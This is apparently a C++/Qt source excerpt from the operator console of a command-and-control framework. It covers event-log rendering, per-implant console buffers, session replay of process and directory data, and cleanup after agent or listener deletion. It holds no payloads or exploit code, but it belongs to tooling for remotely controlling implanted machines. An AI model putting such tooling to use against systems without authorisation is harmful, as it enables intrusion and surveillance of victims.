void MainWindow::setEventRow(int row, const EventEntry &entry)
{
    auto *timeItem = new QTableWidgetItem(entry.time);
    auto *eventItem = new QTableWidgetItem(entry.label);
    auto *agentItem = new QTableWidgetItem(
        entry.agentId.isEmpty() ? QStringLiteral("-") : entry.agentId);
    auto *detailsItem = new QTableWidgetItem(entry.details);
    if (entry.bad) {
        // The shared palette's error accent (palette.h) — the same red
        // the theme QSS paints errors with, not a copied literal.
        timeItem->setForeground(palette::kRed);
        eventItem->setForeground(palette::kRed);
        agentItem->setForeground(palette::kRed);
        detailsItem->setForeground(palette::kRed);
    }
    m_eventLogTable->setItem(row, 0, timeItem);
    m_eventLogTable->setItem(row, 1, eventItem);
    m_eventLogTable->setItem(row, 2, agentItem);
    m_eventLogTable->setItem(row, 3, detailsItem);
}

// Full rebuild after a filter change (the incremental append path skips
// entries that do not match the filter). Pins the view to the newest row:
// changing the filter is a fresh look at the log.
void MainWindow::renderEventLog()
{
    const QString filter = m_eventFilterBox->currentData().toString();
    m_eventLogTable->setRowCount(0);
    int row = 0;
    for (const EventEntry &entry : m_eventLog) {
        if (!filter.isEmpty() && filter != entry.category) {
            continue;
        }
        m_eventLogTable->insertRow(row);
        setEventRow(row, entry);
        ++row;
    }
    m_eventLogTable->verticalScrollBar()->setValue(
        m_eventLogTable->verticalScrollBar()->maximum());
}

void MainWindow::clearEventLog()
{
    m_eventLog.clear();
    m_eventLogTable->setRowCount(0);
}

// Seeds the tab from the server's persisted audit rows (fetched on
// connect): logins and task completions that happened before this client
// came up. The rows arrive newest-first; they are appended oldest-first
// so the tab reads chronologically. Live events stream in over the hub
// from here on.
void MainWindow::onEventsReceived(const QJsonArray &events)
{
    for (int i = events.size() - 1; i >= 0; --i) {
        const QJsonObject event = events.at(i).toObject();
        const QString kind = event.value(QStringLiteral("kind")).toString();
        const QJsonObject payload = event.value(QStringLiteral("payload")).toObject();
        QString agentId = event.value(QStringLiteral("agent_id")).toString();
        const QDateTime when =
            QDateTime::fromString(event.value(QStringLiteral("created_at")).toString(),
                                  Qt::ISODate);
        const QString stamp =
            when.isValid() ? when.toLocalTime().toString(QStringLiteral("HH:mm:ss"))
                           : QStringLiteral("--:--:--");

        QString category = QStringLiteral("system");
        QString label = kind;
        QString details;
        bool bad = false;

        if (kind == QLatin1String("user_login") ||
            kind == QLatin1String("user_login_failed")) {
            // One formatter for the kinds both feeds carry (plan §4.1):
            // the audit payload nests the same username/ip fields the
            // hub event puts at the top level.
            agentId.clear();
            formatSharedEventRow(kind, payload, QString(), category, label,
                                 details, bad);
        } else if (kind == QLatin1String("task_complete")) {
            // Same formatter as the live feed, short form: the audit row
            // persists just task_id + status, so the type/agent clauses
            // the hub event adds are absent (the agent still shows in
            // the Agent column from the row's agent_id).
            formatSharedEventRow(kind, payload, QString(), category, label,
                                 details, bad);
        } else if (kind == QLatin1String("orphan_result")) {
            category = QStringLiteral("tasks");
            label = QStringLiteral("orphan result");
            details = QStringLiteral("result for task %1 (already finished or unknown)")
                          .arg(QString::number(payload.value(QStringLiteral("task_id"))
                                                   .toDouble(),
                                               'f', 0));
        } else {
            details = QString::fromLatin1(
                          QJsonDocument(payload).toJson(QJsonDocument::Compact))
                          .left(400);
        }
        appendEventLog(stamp, category, label, agentId, details, bad);
    }
}

// ------------------------------------------------------------------- console

// The named API-error notification (plan §3.1): every apiError lands
// here — the console line and the bad event-log row are the persistent
// record, the transient status repeats the server's text at the linger
// tier (kStatusErrorMs). Operation context stays out of the message
// itself: the apiError signal carries only the failure text, and
// prefixing it at the call sites would need request/response plumbing.
void MainWindow::onApiError(const QString &message)
{
    appendConsole(QStringLiteral("API error: %1").arg(message));
    appendEventLog(QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss")),
                   QStringLiteral("system"), QStringLiteral("API error"), QString(),
                   message, /*bad=*/true);
    showStatusMessage(message, kStatusErrorMs);
}

void MainWindow::appendConsole(const QString &line, int level)
{
    const QString stamp = QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    m_generalLog.append({level, stamp + QStringLiteral("  ") + line});
    while (m_generalLog.size() > kConsoleBufferLines) {
        m_generalLog.removeFirst();
    }
    // General events are only visible while no implant is selected.
    if (m_selectedAgentId.isEmpty()) {
        renderConsole();
    }
}

void MainWindow::appendAgentLog(const QString &agentId, const QString &line, int level)
{
    const QString stamp = QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    appendAgentLogAt(agentId, stamp, line, level);
}

// Appends one line with an explicit display timestamp (session replay: the
// record's own timestamp, not "now"). Same buffer/cap/render rules.
void MainWindow::appendAgentLogAt(const QString &agentId, const QString &stamp,
                                  const QString &line, int level)
{
    if (agentId.isEmpty()) {
        appendConsole(line, level);
        return;
    }
    QList<LogEntry> &buffer = m_agentLogs[agentId];
    buffer.append({level, stamp + QStringLiteral("  ") + line});
    while (buffer.size() > kConsoleBufferLines) {
        buffer.removeFirst();
    }
    // Only re-render when this implant's log is the one on screen.
    if (agentId == m_selectedAgentId) {
        renderConsole();
    }
}

// Rebuilds an implant's session view from the server's persistent session
// record (fetched once per implant per client run — see onAgentRowChanged):
// the console transcript, the newest ps snapshot, every directory listing
// (oldest first, so newer data wins on collisions) and the working
// directory. Everything routes into the per-agent caches, so a background
// implant's record lands there and shows up when it is selected.
void MainWindow::onAgentSession(const QString &agentId, const QJsonObject &session)
{
    if (agentId.isEmpty() || session.isEmpty()) {
        return;
    }
    const bool selected = agentId == m_selectedAgentId;

    // Console transcript, oldest first. The record's timestamps replace
    // "now" so the replayed log reads like the original session.
    const QJsonArray console = session.value(QStringLiteral("console")).toArray();
    for (const QJsonValue &value : console) {
        const QJsonObject entry = value.toObject();
        const QString text = entry.value(QStringLiteral("text")).toString();
        if (text.isEmpty()) {
            continue;
        }
        const int level = entry.value(QStringLiteral("level")).toInt(kLogInfo);
        QString stamp = QStringLiteral("--:--:--");
        const QDateTime when =
            QDateTime::fromString(entry.value(QStringLiteral("ts")).toString(),
                                  Qt::ISODateWithMs);
        if (when.isValid()) {
            stamp = when.time().toString(QStringLiteral("HH:mm:ss"));
        }
        appendAgentLogAt(agentId, stamp, text, level);
    }

    // Working directory (cd tasks): restores the command prompt.
    const QString cwd = session.value(QStringLiteral("cwd")).toString();
    if (!cwd.isEmpty()) {
        m_agentCwd.insert(agentId, cwd);
        if (selected) {
            m_commandCwd = cwd;
            updateCommandPrompt();
        }
    }

    // Process tree: the newest `ps` snapshot (reconstruction takes the
    // newest process row; the older ones are history).
    const QString psText = session.value(QStringLiteral("process")).toObject()
                             .value(QStringLiteral("stdout"))
                             .toString();
    if (!psText.isEmpty()) {
        m_processTree->ingestPs(agentId, psText);
    }

    // File browser: every listing oldest first — each merge supersedes the
    // older data for the folders it covers (a folder listed twice ends up
    // with the newest listing).
    const QJsonArray listings = session.value(QStringLiteral("listings")).toArray();
    for (const QJsonValue &value : listings) {
        const QString listing =
            value.toObject().value(QStringLiteral("listing")).toString();
        if (!listing.isEmpty()) {
            m_filesBrowser->seedListing(agentId, listing);
        }
    }

    if (selected) {
        renderConsole();
    }
}

void MainWindow::renderConsole()
{
    // setPlainText() replaces the document and yanks the view back to the
    // top (the clear-and-reinsert collapses the scroll range, so even a
    // mid-log position gets clamped to 0). Remember where the reader was:
    // at the bottom (the tailing position) jump back to the newest line
    // after the swap; anywhere else restore the exact offset so reading
    // history is not interrupted by the next update.
    QScrollBar *bar = m_console->verticalScrollBar();
    const int offset = bar->value();
    const bool followTail = bar->maximum() - bar->value() <= 4;

    const QList<LogEntry> &source =
        m_selectedAgentId.isEmpty() ? m_generalLog : m_agentLogs.value(m_selectedAgentId);
    QStringList lines;
    lines.reserve(static_cast<int>(source.size()));
    for (const LogEntry &entry : source) {
        if (entry.level >= m_logLevel) {
            lines << entry.text;
        }
    }
    m_console->setPlainText(lines.join(QLatin1Char('\n')));

    if (followTail) {
        bar->setValue(bar->maximum());
    } else {
        bar->setValue(offset);
    }
}

// Agent-deletion cleanup shared by both notification paths (plan §4.1):
// the REST success callback and the ws agent_deleted handler. The
// originating client gets both notifications (the hub fans out to every
// socket, including the one whose REST call triggered the broadcast),
// so this runs twice by design — every step is idempotent and the
// second pass is a no-op. What each path SAYS stays with the caller:
// the REST confirmation is operator-facing (Info), the ws echo is
// redundant telemetry (Debug) — that level split is the existing
// dedupe for the console note, and the Event log row is written by the
// ws path alone (recordServerEvent), never here.
void MainWindow::cleanupAgentDeletion(const QString &agentId)
{
    const bool wasSelected = agentId == m_selectedAgentId;
    forgetAgent(agentId);
    if (wasSelected) {
        m_selectedAgentId.clear();
        m_graphView->setSelectedAgent(QString());
        populateTasksTable({});
        m_commandBar->setVisible(false);
        m_selectedAgentName.clear();
        m_selectedAgentJson = QJsonObject{};
        m_commandCwd.clear();
        renderConsole();
    }
    scheduleAgentRefresh();
}

// Listener-deletion cleanup shared by both notification paths (plan
// §4.1): the REST success callback and the ws listener_deleted handler.
// Drops the stale selection and refreshes the two lists whose records
// changed — the listeners feed loses the row, and the agents refresh
// covers the attribution the server nulled (ON DELETE SET NULL). Same
// level split and idempotence as cleanupAgentDeletion; the Event log
// row again comes from the ws path alone.
void MainWindow::cleanupListenerDeletion(const QString &listenerId)
{
    if (listenerId == m_selectedListenerId) {
        m_selectedListenerId.clear();
    }
    scheduleListenerRefresh();
    scheduleAgentRefresh(); // attribution nulled by ON DELETE SET NULL
}

// Drops every cached per-agent scrap for an implant that is gone: its
// console buffer, working directory, pending dispatch matches, and the
// Files/Processes/Screenshots/Downloads tabs' per-agent state.
void MainWindow::forgetAgent(const QString &agentId)
{
    m_agentLogs.remove(agentId);
    m_agentCwd.remove(agentId);
    m_rehydrated.remove(agentId);
    // Drop it from the cached rows too, so a listener-triggered
    // re-populate can't resurrect the deleted row before the next
    // agent refresh.
    for (int i = m_agents.size() - 1; i >= 0; --i) {
        if (m_agents.at(i).toObject()
                .value(QStringLiteral("id"))
                .toString() == agentId) {
            m_agents.removeAt(i);
        }
    }
    for (int i = m_consoleDispatches.size() - 1; i >= 0; --i) {
        if (m_consoleDispatches.at(i).agentId == agentId) {
            m_consoleDispatches.removeAt(i);
        }
    }
    m_filesBrowser->dropAgent(agentId);
    m_processTree->dropAgent(agentId);
    m_screenshotsViewer->dropAgent(agentId);
    m_downloadsViewer->dropAgent(agentId);
}

// Headless demo driver hook (plan §4.2): route through the single
// selection path (selectAgentRow — a no-op when the id matches no row)
// and then check that the current row actually carries the id, so the
// driver can tell "selected" from "not found" without duplicating the
// table's id scan.
bool MainWindow::selectAgentById(const QString &agentId)
{
    if (agentId.isEmpty()) {
        return false;
    }
    selectAgentRow(agentId);
    const int row = m_agentsTable->currentRow();
    const QTableWidgetItem *item =
        row >= 0 ? m_agentsTable->item(row, 0) : nullptr;
    return item && item->data(Qt::UserRole).toString() == agentId;
}
